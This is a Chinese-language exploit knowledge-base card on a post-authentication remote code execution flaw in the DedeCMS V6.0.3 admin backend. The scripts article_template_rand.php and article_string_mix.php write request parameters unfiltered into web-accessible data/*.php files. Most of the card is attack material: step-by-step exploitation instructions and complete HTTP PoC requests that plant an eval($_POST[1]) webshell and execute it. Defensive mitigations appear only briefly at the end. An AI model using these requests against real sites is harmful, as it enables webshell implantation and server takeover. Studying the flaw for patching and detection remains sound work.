---
id: web-php-rce-dedecms-v6-template-rand-string-mix-param-file-write
title: DedeCMS V6.0.3 后台 article_template_rand/article_string_mix：请求参数直写 data/*.php 数据文件导致代码执行
type: scenario
domain: web
path: web/php/rce
technique: dedecms-v6-param-fwrite-web-accessible-php-data-file
tags:
- php
- dedecms
- cms
- rce
- file-write
- backend
- csrf-token
- data-dir
cve: []
severity: high
confidence: high
status: verified
created: '2026-11-16'
updated: '2026-11-16'
verification:
  verified_by: verifier-V870
  verified_at: '2026-11-16T18:14:05+08:00'
  notes: 已对照原文图11-19核对：templates/allsource 经 stripslashes 直写 data/*.php 数据文件、CheckCSRF 仅校验同会话 token；原文访问 /data/template.rand.php 得到 phpinfo 已实测。未验证点：受影响版本仅原文测试环境 V6.0.3。
url: /docs/web/php/rce/web-php-rce-dedecms-v6-template-rand-string-mix-param-file-write/
draft: false
kb_aliases:
- DedeCMS V6 后台 RCE
- article_template_rand.php getshell
- article_string_mix.php getshell
- template.rand.php
- downmix.data.php
- templates 参数写马
- allsource 参数写马
---

## 一句话结论

DedeCMS V6.0.3 后台两个功能页把请求参数原样 `fwrite` 到 `DEDEDATA`（站点 `/data` 目录）下 web 可直接访问的 `.php` 数据文件：`article_template_rand.php` 的 `templates` → `data/template.rand.php`，`article_string_mix.php` 的 `allsource` → `data/downmix.data.php`；参数只经过 `stripslashes`、写入前只校验与 Cookie 同值的 CSRF token，因此管理员会话下写入 `<?php ... ?>` 后直接请求该数据文件即执行任意 PHP，可写成一句话/冰蝎等 WebShell。

## 原理

- `article_template_rand.php` 顶部 `CheckPurview('sys_StringMix')` 做后台权限校验，然后 `$templates = empty($templates) ? '' : stripslashes($templates);`，目标文件固定 `$m_file = DEDEDATA . '/template.rand.php'`。
- `dopost=save` 分支先 `CheckCSRF()`，随后 `fopen($m_file, 'w')` → `fwrite($fp, $templates)` → `fclose($fp)`，全程没有危险字符/标签过滤，`stripslashes` 只去掉反斜杠，不影响 `<?php phpinfo();?>` 之类的代码。
- `article_string_mix.php` 结构相同：`$allsource` 只 `stripslashes`，`$m_file = DEDEDATA . '/downmix.data.php'`，`dopost=save` 时同样的 `fopen/fwrite/fclose`。
- 为什么写入的代码会被执行：`DEDEDATA` 指向站点根下的 `/data` 目录，`template.rand.php`、`downmix.data.php` 都是 web 可访问的 `.php` 文件，Web 服务器按扩展名交给 PHP 解析；原文访问 `http://w.scy/data/template.rand.php` 得到 `phpinfo()` 页面即证明这一点。
- CSRF token 不是防护：`CheckCSRF()` 校验的是请求里的 `_csrf_token` 与当前会话 Cookie `dede_csrf_token` 是否一致；攻击者使用自己的管理员会话，从任意后台页面或 Cookie 读到该值后原样回填即可通过，真正的门槛只有管理员权限。

## 触发条件

- 已取得 DedeCMS V6 后台管理员会话（`sys_StringMix` 权限）。
- `DEDEDATA` 目录可写且位于 web 根内，`.php` 数据文件可被直接访问执行（原文环境满足）。
- 需要携带与 Cookie 一致的 `_csrf_token`（取自身会话即可，不构成障碍）。

## 利用步骤

入口一：`article_template_rand.php`

1. 登录后台，从 Cookie 记录 `dede_csrf_token` 的值。
2. 提交 `POST /dede/article_template_rand.php?dopost=save`，body 为 `_csrf_token=<该值>&templates=<?php phpinfo();?>`；也可把 `templates` 放在 query 上（原文 PoC 即 `?dopost=save&templates=<?=eval($_POST[1]);`）。
3. 响应/源码确认写入后，访问 `http://target/data/template.rand.php` 看到 phpinfo 或执行 POST 参数。

入口二：`article_string_mix.php`

1. 同样准备 `_csrf_token`。
2. 提交 `POST /dede/article_string_mix.php?dopost=save`，body 为 `allsource=<?php phpinfo();&_csrf_token=<该值>`。
3. 访问 `http://target/data/downmix.data.php` 执行。

## PoC

入口一（写入 phpinfo，原文完整请求）：

```http
POST /dede/article_template_rand.php?dopost=save HTTP/1.1
Host: target
Content-Type: application/x-www-form-urlencoded
Cookie: PHPSESSID=<管理员会话>; dede_csrf_token=<自己会话的 token>; ...

_csrf_token=<同一个 token>&templates=<?php phpinfo();?>
```

写入 WebShell（原文写法，`templates` 放 query）：

```http
POST /dede/article_template_rand.php?dopost=save&templates=<?=eval($_POST[1]); HTTP/1.1
Host: target
Content-Type: application/x-www-form-urlencoded
Cookie: ...; dede_csrf_token=<token>; ...

_csrf_token=<token>
```

随后 `POST /data/template.rand.php`，body `1=phpinfo();`。

入口二：

```http
POST /dede/article_string_mix.php?dopost=save HTTP/1.1
Host: target
Content-Type: application/x-www-form-urlencoded
Cookie: ...; dede_csrf_token=<token>; ...

allsource=<?php phpinfo();&_csrf_token=<token>
```

随后访问 `/data/downmix.data.php`。

## 变体与关联

- 同 CMS 的栏目/自由列表生成页字段注入（本批另一张卡 `web-php-rce-dedecms-v6-column-freelist-field-php-page`）也是「后台可控文本落进 .php 文件」，但那是生成静态页流程，入口与目标文件不同。
- 旧版本 DedeCMS 的同类思路：`data/password.data.php` 拼接（CVE-2022-36216 链）、homepageset/makehtml 写文件、单页文档 filename 编译等，入口均不同；本卡是 V6 独立重写后的「参数直写数据文件」实现。
- `stripslashes` 在数据含 `\'`、`\"` 时会去掉转义反斜杠，若后续把内容拼进单引号字符串，可能进一步放大为 SQL/代码注入，但原文未展开。

## 检测与防御

- 禁止 `/data` 目录解析 PHP（Nginx/Apache 对该目录限制或移出 web 根），并拒绝外部直接访问 `data/*.php` 数据文件。
- 删除或限制后台 `article_template_rand.php`、`article_string_mix.php` 等一次性维护脚本；确需保留时对写入内容做白名单并在写入前提示。
- CSRF token 之外增加二次确认与操作审计；后台账号最小权限，`sys_StringMix` 仅授予必要人员。

## 参考验证要点

- 原文图 11：`article_template_rand.php` 源码，`$templates` 仅 `stripslashes`，`$m_file = DEDEDATA . '/template.rand.php'`，`dopost=save` 时 `fwrite($fp,$templates)`。
- 原文图 14/15/17：`src/data/template.rand.php` 被写入 `<?php phpinfo();?>` 与 `<?=eval($_POST[1]);`。
- 原文图 18：浏览器访问 `/data/template.rand.php` 显示 PHP 7.2.9 phpinfo，证明数据文件被执行。
- 原文图 19：`article_string_mix.php` 中 `$allsource` → `DEDEDATA . '/downmix.data.php'` 的同样写入逻辑。
